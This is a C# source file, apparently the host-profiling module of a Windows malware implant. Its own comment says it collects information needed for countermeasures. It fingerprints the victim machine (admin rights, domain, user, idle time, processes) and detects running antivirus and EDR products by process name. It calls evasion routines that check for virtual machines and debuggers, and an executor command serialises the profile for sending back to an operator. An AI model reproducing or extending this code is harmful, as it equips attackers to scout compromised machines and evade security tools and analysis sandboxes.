// F7 环境画像采集（Windows C#）：仅收集对抗所需信息，失败给空/默认。
using System;
using System.Collections.Generic;
using System.Diagnostics;
using System.Globalization;
using System.IO;
using System.Runtime.InteropServices;
using System.Security.Principal;

namespace Yj
{
    public static class EnvProbe
    {
        [StructLayout(LayoutKind.Sequential)]
        struct LASTINPUTINFO { public uint cbSize; public uint dwTime; }
        [StructLayout(LayoutKind.Sequential)]
        struct MEMORYSTATUSEX
        {
            public uint dwLength; public uint dwMemoryLoad;
            public ulong ullTotalPhys; public ulong ullAvailPhys;
            public ulong ullTotalPageFile; public ulong ullAvailPageFile;
            public ulong ullTotalVirtual; public ulong ullAvailVirtual;
            public ulong ullAvailExtendedVirtual;
        }
        [StructLayout(LayoutKind.Sequential)]
        struct SYSTEM_POWER_STATUS
        {
            public byte ACLineStatus; public byte BatteryFlag; public byte BatteryLifePercent;
            public byte SystemStatusFlag; public uint BatteryLifeTime; public uint BatteryFullLifeTime;
        }
        [DllImport("kernel32.dll")] static extern ulong GetTickCount64();
        [DllImport("kernel32.dll")] static extern bool GlobalMemoryStatusEx(ref MEMORYSTATUSEX st);
        [DllImport("kernel32.dll")] static extern bool GetSystemPowerStatus(ref SYSTEM_POWER_STATUS st);
        [DllImport("user32.dll")] static extern bool GetLastInputInfo(ref LASTINPUTINFO li);
        [DllImport("kernel32.dll")] static extern uint GetTickCount();

        static readonly string[][] ProdTable = new string[][] {
            new string[] {"Microsoft Defender","av","microsoft","msmpeng.exe,mpdefendercore.exe,mssense.exe"},
            new string[] {"360","av","qihoo","zhudongfangyu.exe,360tray.exe,360sd.exe"},
            new string[] {"Huorong","av","huorong","hipstray.exe,hipsdaemon.exe,wsctrl.exe"},
            new string[] {"Tencent PC Manager","av","tencent","qqpctray.exe,qqpcrt.exe"},
            new string[] {"Kaspersky","av","kaspersky","avp.exe,avpui.exe"},
            new string[] {"CrowdStrike Falcon","edr","crowdstrike","csfalconservice.exe,csfalconcontainer.exe"},
            new string[] {"SentinelOne","edr","sentinelone","sentinelagent.exe,sentinelone.exe"},
            new string[] {"Elastic Endpoint","edr","elastic","elastic-endpoint.exe"},
            new string[] {"Cortex XDR","edr","paloalto","cortex-xdr-payload.exe,cyserver.exe"},
            new string[] {"Wazuh","edr","wazuh","wazuh-agentd.exe,wazuh-agent.exe"},
            new string[] {"osquery","edr","osquery","osqueryd.exe"}
        };

        public static Dictionary<string, object> Collect()
        {
            var env = new Dictionary<string, object>();
            try
            {
                bool admin = false;
                try
                {
                    var id = WindowsIdentity.GetCurrent();
                    admin = new WindowsPrincipal(id).IsInRole(WindowsBuiltInRole.Administrator);
                }
                catch (Exception) { }
                string machine = Environment.MachineName;
                string domain = Environment.UserDomainName ?? "";
                double uptime = 0;
                try { uptime = GetTickCount64() / 1000.0; } catch (Exception) { }
                long memMb = 0;
                try
                {
                    MEMORYSTATUSEX ms = new MEMORYSTATUSEX();
                    ms.dwLength = (uint)Marshal.SizeOf(typeof(MEMORYSTATUSEX));
                    if (GlobalMemoryStatusEx(ref ms)) memMb = (long)(ms.ullTotalPhys / 1048576UL);
                }
                catch (Exception) { }
                long diskMb = 0;
                try
                {
                    string root = Path.GetPathRoot(Environment.SystemDirectory);
                    diskMb = new DriveInfo(root).AvailableFreeSpace / 1048576L;
                }
                catch (Exception) { }
                bool batPresent = false, onAc = true;
                try
                {
                    SYSTEM_POWER_STATUS sp = new SYSTEM_POWER_STATUS();
                    if (GetSystemPowerStatus(ref sp))
                    {
                        batPresent = sp.BatteryFlag != 128 && sp.BatteryFlag != 255;
                        onAc = sp.ACLineStatus != 0;
                    }
                }
                catch (Exception) { }
                double idle = 0;
                try
                {
                    LASTINPUTINFO li = new LASTINPUTINFO();
                    li.cbSize = (uint)Marshal.SizeOf(typeof(LASTINPUTINFO));
                    if (GetLastInputInfo(ref li))
                        idle = unchecked(GetTickCount() - li.dwTime) / 1000.0;
                }
                catch (Exception) { }

                var procs = new List<object>();
                var procNames = new List<string>();
                try
                {
                    Process[] ps = Process.GetProcesses();
                    for (int i = 0; i < ps.Length && procs.Count < 256; i++)
                    {
                        try
                        {
                            string n = ps[i].ProcessName ?? "";
                            if (n.Length == 0) continue;
                            if (!n.EndsWith(".exe", StringComparison.OrdinalIgnoreCase)) n += ".exe";
                            if (!procNames.Contains(n)) { procNames.Add(n); procs.Add(n); }
                        }
                        catch (Exception) { }
                    }
                }
                catch (Exception) { }
                var products = new List<object>();
                for (int i = 0; i < ProdTable.Length; i++)
                {
                    string[] row = ProdTable[i];
                    string[] sigs = row[3].Split(',');
                    var hits = new List<object>();
                    for (int j = 0; j < sigs.Length; j++)
                    {
                        for (int k = 0; k < procNames.Count; k++)
                            if (string.Equals(procNames[k], sigs[j], StringComparison.OrdinalIgnoreCase))
                            { hits.Add(procNames[k]); break; }
                    }
                    if (hits.Count == 0) continue;
                    var p = new Dictionary<string, object>();
                    p["name"] = row[0]; p["kind"] = row[1]; p["running"] = true;
                    p["vendor"] = row[2]; p["sources"] = hits;
                    products.Add(p);
                }
                var vmSigns = new List<object>();
                bool isVm = false;
                try
                {
                    string vs = Evasion.VCheck();
                    if (!string.IsNullOrEmpty(vs))
                    {
                        isVm = true;
                        string[] parts = vs.Split(new string[] { "; " }, StringSplitOptions.RemoveEmptyEntries);
                        for (int i = 0; i < parts.Length; i++) vmSigns.Add(parts[i]);
                    }
                }
                catch (Exception) { }
                bool dbg = false;
                try { dbg = Evasion.DCheck(); } catch (Exception) { }
                var dbgSigns = new List<object>();
                if (dbg) dbgSigns.Add("debugger");
                var vm = new Dictionary<string, object>();
                vm["is_vm"] = isVm; vm["signs"] = vmSigns;
                var debugger = new Dictionary<string, object>();
                debugger["present"] = dbg; debugger["signs"] = dbgSigns;
                var battery = new Dictionary<string, object>();
                battery["present"] = batPresent; battery["on_ac"] = onAc;
                var user = new Dictionary<string, object>();
                user["name"] = Environment.UserName; user["idle_s"] = idle; user["session"] = "console";
                var loc = new Dictionary<string, object>();
                try { loc["lang"] = CultureInfo.CurrentCulture.Name; } catch (Exception) { loc["lang"] = ""; }
                try { loc["tz_offset_min"] = (long)TimeZoneInfo.Local.GetUtcOffset(DateTime.Now).TotalMinutes; }
                catch (Exception) { loc["tz_offset_min"] = 0L; }

                env["os"] = "Windows";
                env["os_version"] = Environment.OSVersion.Version.ToString();
                env["arch"] = Environment.Is64BitOperatingSystem ? "x64" : "x86";
                env["is_admin"] = admin;
                env["is_domain"] = domain.Length > 0 && !string.Equals(domain, machine, StringComparison.OrdinalIgnoreCase);
                env["domain"] = domain;
                env["integrity"] = admin ? "high" : "medium";
                env["uptime_s"] = uptime;
                env["boot_time"] = (long)(DateTime.UtcNow - new DateTime(1970, 1, 1)).TotalSeconds - (long)uptime;
                env["cpu_count"] = (long)Environment.ProcessorCount;
                env["mem_mb"] = memMb;
                env["disk_free_mb"] = diskMb;
                env["battery"] = battery;
                env["user"] = user;
                env["locale"] = loc;
                env["vm"] = vm;
                env["debugger"] = debugger;
                env["security_products"] = products;
                env["processes"] = procs;
                env["domain_joined"] = (bool)env["is_domain"];
                env["hostname"] = machine;
                env["parent_process"] = "";
                env["lang"] = "cs";
            }
            catch (Exception)
            {
                env["os"] = "Windows"; env["arch"] = Environment.Is64BitOperatingSystem ? "x64" : "x86";
                env["lang"] = "cs";
            }
            return env;
        }
    }

    public partial class Executor
    {
        void CmdProfile(Dictionary<string, object> args, EmitFn emit)
        {
            emit(Utf8(MiniJson.Stringify(EnvProbe.Collect())), true, 0);
        }
    }
}
